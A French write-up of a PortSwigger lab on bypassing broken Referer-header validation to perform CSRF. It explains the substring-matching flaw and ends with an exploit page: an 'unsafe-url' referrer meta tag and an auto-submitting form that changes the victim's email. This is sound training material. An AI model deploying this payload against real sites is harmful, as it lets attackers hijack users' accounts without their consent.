---
icon: repeat
---

# CSRF - Validation Referer vulnérable

### CSRF with broken Referer validation

{% embed url="https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-broken" %}

La fonctionnalité de changement d’email du site tente de bloquer les requêtes cross-domain en vérifiant l’en-tête **Referer**, mais la logique de détection est contournable. L’objectif du labo : héberger sur le serveur d’exploit une page HTML qui réalise un CSRF pour modifier l’adresse e-mail du visiteur.

### Compte à utiliser

* **Utilisateur** : `wiener`
* **Mot de passe** : `peter`

Si le `Referer` provient d’un domaine différent, la requête est refusée.

<figure><img src="../../.gitbook/assets/image (3066).png" alt=""><figcaption></figcaption></figure>

Si le header `Referer` est absent, la vérification échoue aussi (la requête est refusée).

<figure><img src="../../.gitbook/assets/image (3067).png" alt=""><figcaption></figcaption></figure>

* La validation cherche un **match** contenant une certaine chaîne dans le `Referer`. Elle accepte donc un `Referer` qui **contient** cette chaîne, même s’il y a du texte supplémentaire autour.
* Exemple de chaîne acceptée détectée :\
  `https://JORD4N.PRO0aa7004f039e530680480331005c00f0.web-security-academy.net`

<figure><img src="../../.gitbook/assets/image (3068).png" alt=""><figcaption></figcaption></figure>

#### Bypass observé

* Plutôt que d’envoyer la requête depuis `/exploit`, on peut faire en sorte que le `Referer` contienne la chaîne acceptée (par exemple en construisant une URL qui inclut cette chaîne).

<kbd>/0aa7004f039e530680480331005c00f0.web-security-academy.net</kbd>

<figure><img src="../../.gitbook/assets/image (3069).png" alt=""><figcaption></figcaption></figure>

* Les navigateurs imposent des restrictions de sécurité qui empêchent d’envoyer arbitrairement certaines formes de `Referer`. Pour forcer l’envoi du `Referer` complet depuis la page d’exploit, ajouter la meta-directive suivante dans le `<head>` :

```html
<meta name="referrer" content="unsafe-url">
```

Cette directive indique au navigateur d’envoyer l’URL de la page d’origine complète comme `Referer` même en cas de navigation cross-origin (comportement « unsafe »).

```html
<head>
   <meta name="referrer" content="unsafe-url">
</head>

<form class="login-form" name="change-email-form" action="https://0aa7004f039e530680480331005c00f0.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hacked@jord4n.pro">
</form>

<script>
document.forms[0].submit();
</script>
```
